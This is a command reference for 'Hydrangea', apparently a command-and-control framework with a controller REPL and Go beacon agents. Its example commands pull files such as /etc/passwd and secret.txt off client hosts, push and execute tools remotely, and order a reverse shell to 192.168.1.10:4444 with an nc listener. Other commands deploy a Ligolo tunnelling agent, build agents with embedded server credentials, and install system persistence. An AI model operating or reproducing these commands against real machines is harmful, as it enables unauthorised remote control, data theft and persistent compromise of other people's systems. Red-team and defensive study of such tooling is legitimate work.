# Hydrangea Controller REPL – Command Reference

---

## Starting the Controller

```bash
# Basic connection
poetry run hydrangea-ctl --host 127.0.0.1 --port 9000 --auth-token supersecret

# With TLS (fingerprint from the server startup banner)
poetry run hydrangea-ctl --host 127.0.0.1 --port 9000 --auth-token supersecret \
  --tls --tls-fingerprint AA:BB:CC:...

# A fingerprint alone implies --tls
poetry run hydrangea-ctl --port 9000 --auth-token supersecret \
  --tls-fingerprint AA:BB:CC:...

# Auto-start a server instance then open the REPL
poetry run hydrangea-ctl --port 9000 --auth-token supersecret --start-srv

# UI flags
poetry run hydrangea-ctl --port 9000 --auth-token supersecret \
  --no-color --no-banner --quiet
```

The controller probes the server with a `clients` call before entering the REPL. If the server is unreachable or rejects the token, it exits immediately with an error. REPL history is persisted to `~/.hydrangea_history`.

---

## REPL Commands

---

## use

Set the active client context for subsequent commands. While a client is active, `--client` can be omitted from all other commands.

**Arguments**

* `client` – Client ID to activate.

**Examples**

```
>> use laptop1
>> list --path /var/log        # targets laptop1 implicitly
```

---

## unuse

Clear the active client. If an ID is given, it only clears when that ID matches the current context.

**Arguments**

* `client` (optional) – ID to unuse (must match current context to take effect).

**Examples**

```
>> unuse
>> unuse laptop1
```

---

## clients

List all currently connected clients.

**Examples**

```
>> clients
```

---

## ping

Send a PING to a client and wait for the PONG. Displays the round-trip time in milliseconds.

**Arguments**

* `--client <id>` (optional) – Target client. Uses active context if omitted.
* `--timeout <sec>` – How long to wait for PONG before giving up. Default: 5.

**Examples**

```
>> ping --client laptop1
>> use laptop1
>> ping
>> ping --timeout 2
```

Output on success: `Pong from laptop1  (12 ms)`. Times out with an error if the client doesn't respond within the timeout.

---

## list

List a directory on the client. Waits for the result and renders it by default.

**Arguments**

* `--client <id>` (optional)
* `--path <p>` (default: `.`)
* `--no-wait` – Queue the order without blocking (result goes to server log only).
* `--timeout <sec>` – How long to wait for the result. Default: 10.

**Examples**

```
>> list --client laptop1 --path /etc
>> list --path /var/log
>> list --path C:\Users --timeout 30
>> list --path /tmp --no-wait
```

With `--no-wait`, the order is queued and the controller returns `QUEUED` immediately. Results are written to the server log only.

---

## pull

Pull a file from the client to the server's storage.

**Arguments**

* `--client <id>` (optional)
* `--src <path>` – File path on the client (absolute or relative to client root).
* `--dest <path>` – Save path on the server. Relative paths land in `server_storage/<client_id>/`.

**Examples**

```
>> pull --client laptop1 --src /etc/passwd --dest passwd.copy
>> pull --src C:\Users\user\secret.txt --dest /tmp/secret.txt
```

Pull is always fire-and-forget (`QUEUED`). The file appears on the server once the client processes the order.

---

## push

Push a local file from the controller machine to a client.

**Arguments**

* `--client <id>` (optional)
* `--src <path>` – Local file to send.
* `--dest <path>` – Destination path on the client (absolute or relative to client root).

**Examples**

```
>> push --client laptop1 --src ./script.sh --dest /tmp/script.sh
>> push --src ./tool.exe --dest C:\Windows\Temp\tool.exe
```

---

## exec

Execute a command on the client and wait for the result.

**Arguments**

* `--client <id>` (optional)
* `--command <cmd>` – Command string or JSON array (e.g. `'["ls","-la"]'`).
* `--shell` – Run via the platform shell (`cmd.exe /C` on Windows, `/bin/sh -lc` on Unix).
* `--cwd <dir>` – Working directory on client.
* `--timeout <sec>` – Default: 30.

**Examples**

```
>> exec --command "uname -a" --shell
>> exec --command '["cat", "/etc/hostname"]'
>> exec --command "ipconfig /all" --shell --client win-box
>> exec --command "long_script.sh" --shell --timeout 120 --cwd /opt
```

Output is printed in a table with `rc`, `stdout`, and `stderr`. `rc = -1` means the process timed out or failed to start.

---

## session

Fetch system/session information from a client.

**Arguments**

* `--client <id>` (optional)
* `--timeout <sec>` (default: 1)

**Examples**

```
>> session --client laptop1
>> session
```

Returns: platform, OS, Go version, architecture, PID, username, hostname, cwd, root base, and executable path. Default timeout is 10 s.

---

## reverse-shell

Tell a client to connect back as a reverse shell.

**Arguments**

* `controller_addr` – `host:port` to dial back (your listener address).
* `--client <id>` (optional)

**Examples**

```
>> reverse-shell 192.168.1.10:4444 --client laptop1
```

> **Start your listener before issuing this command.** The agent dials immediately on receiving the order.

The shell is spawned in a background goroutine on the agent — the C2 connection stays alive. Use `nc -lvnp 4444` or any standard reverse shell listener.

---

## port-forward

Upload a Ligolo agent binary to the client and launch it.

**Arguments**

* `--ligolo-path <path>` – Path to the Ligolo binary on the controller machine.
* `--connect-args "<args>"` – Arguments passed after `--connect` to the Ligolo agent.
* `--client <id>` (optional)

**Examples**

```
>> port-forward --ligolo-path ./ligolo-ng_agent_linux_amd64 \
     --connect-args "10.0.0.5:11601 -selfcert" --client laptop1
```

Internally, the controller first `push`es the binary (landing it relative to the client's root), then sends a `PORT_FORWARD` order. The agent sets executable permissions on Unix and starts the process detached.

---

## build-client

Compile Go agents with server details embedded at build time.

**Arguments**

* `--server-host <host>` – Defaults to the controller's `--host`.
* `--server-port <port>` – Defaults to the controller's `--port`.
* `--build-auth-token <token>` – Defaults to the controller's `--auth-token`.
* `--client-id <id>` – Leave empty to use hostname at runtime.
* `--out <dir>` – Output directory. Default: `./dist`.
* `--os <linux|windows>` (repeatable) – Defaults to both if omitted.
* `--arch <amd64|arm64>` – Default: `amd64`.
* `--build-tls` – Bake `DefaultTLSEnabled=true` into the binary.
* `--build-tls-fingerprint <hex>` – Bake TLS fingerprint; implies `--build-tls`.
* `--agent-path <path>` – Use a custom Go agent source tree instead of `./client/go`.

**Examples**

```
# Plain TCP agents for both Linux and Windows
>> build-client --server-host 10.0.0.5 --server-port 9000 \
     --build-auth-token supersecret --os linux --os windows

# TLS-pinned agents (fingerprint from server banner)
>> build-client --server-host 10.0.0.5 --server-port 9000 \
     --build-auth-token supersecret \
     --build-tls --build-tls-fingerprint AA:BB:CC:... \
     --os linux --os windows

# ARM64 Linux only
>> build-client --server-host 10.0.0.5 --server-port 9000 \
     --build-auth-token supersecret --os linux --arch arm64
```

Output files are named `hydrangea-client-<os>-<arch>[.exe]` and placed in `--out` (resolved relative to the REPL's working directory, not the Go source tree).

---

## server-status

Show the server's health and recent log tail.

**Examples**

```
>> server-status
```

Returns: status (`running`), connected agent count, and last 10 log entries from the server's in-memory buffer.

---

## local

Run a local shell command on the controller machine (5-minute timeout).

**Arguments**

* `local_command` – The command to run (passed to the system shell).

**Examples**

```
>> local ls -la ./dist
>> local nc -lvnp 4444
>> local openssl x509 -in hydrangea.crt -noout -fingerprint -sha256
```

---

## help

Show help for all commands or a specific one.

**Examples**

```
>> help
>> help exec
>> help build-client
```

---

## quit / exit

Exit the REPL console.

**Examples**

```
>> quit
>> exit
```

---

# Hydrangea Agent — CLI Reference

```
./hydrangea-client-linux-amd64 -h
Usage of ./hydrangea-client-linux-amd64:
  -auth-token string
        Auth token (default "supersecret")
  -client-id string
        Client ID (default: hostname) (default "default-hydrangea-beacon")
  -debug
        Print debug info and exit
  -device-info
        Print device information and exit
  -persist
        Schedule persistence on the system (requires appropriate permissions)
  -port int
        Server port (default 9000)
  -root string
        Base directory for relative paths (default ".")
  -server string
        Server IP/host (default "127.0.0.1")
  -test-connection
        Test connection to server and exit
  -tls
        Connect to server using TLS
  -tls-fingerprint string
        Expected SHA-256 fingerprint of server TLS cert (hex, colons optional); implies -tls
```

---

## connect (default)

Run the beacon loop with the embedded or overridden connection parameters. Reconnects automatically with jitter on disconnect.

**Examples**

```bash
# Use baked-in parameters
./hydrangea-client

# Override specific parameters
./hydrangea-client --auth-token NewToken123 --port 8888

# TLS connection with fingerprint pinning
./hydrangea-client --tls --tls-fingerprint AA:BB:CC:...
```

---

## debug

Print current connection parameters and exit. Verifies what was baked in at build time.

**Examples**

```bash
$ ./hydrangea-client --debug
Server: 127.0.0.1
Port: 9000
Auth Token: secret
Client ID: default
Root: .
```

---

## device-info

Gather detailed system information from the host and exit. See the [Agents page](agents.md#device-info) for the full list of collected fields.

**Examples**

```bash
./hydrangea-client --device-info
```

---

## test-connection

Perform a single `REGISTER` handshake and exit. Uses a temporary `test-connection-<N>` client ID that the server acknowledges without storing a session. Exit code is `0` on success, `1` on failure.

**Examples**

```bash
# Test with baked-in parameters
./hydrangea-client --test-connection

# Test with TLS
./hydrangea-client --tls --tls-fingerprint AA:BB:CC:... --test-connection

# Test with overridden parameters
./hydrangea-client --auth-token NewToken123 --port 8888 --test-connection
```

---

## persist

Install system persistence and exit. Connection parameters (including TLS flags if active) are embedded in the persistence entry.

**Examples**

```bash
# Persist with baked-in parameters
./hydrangea-client --persist

# Persist with overridden parameters
./hydrangea-client --auth-token NewToken123 --port 8888 --tls --persist
```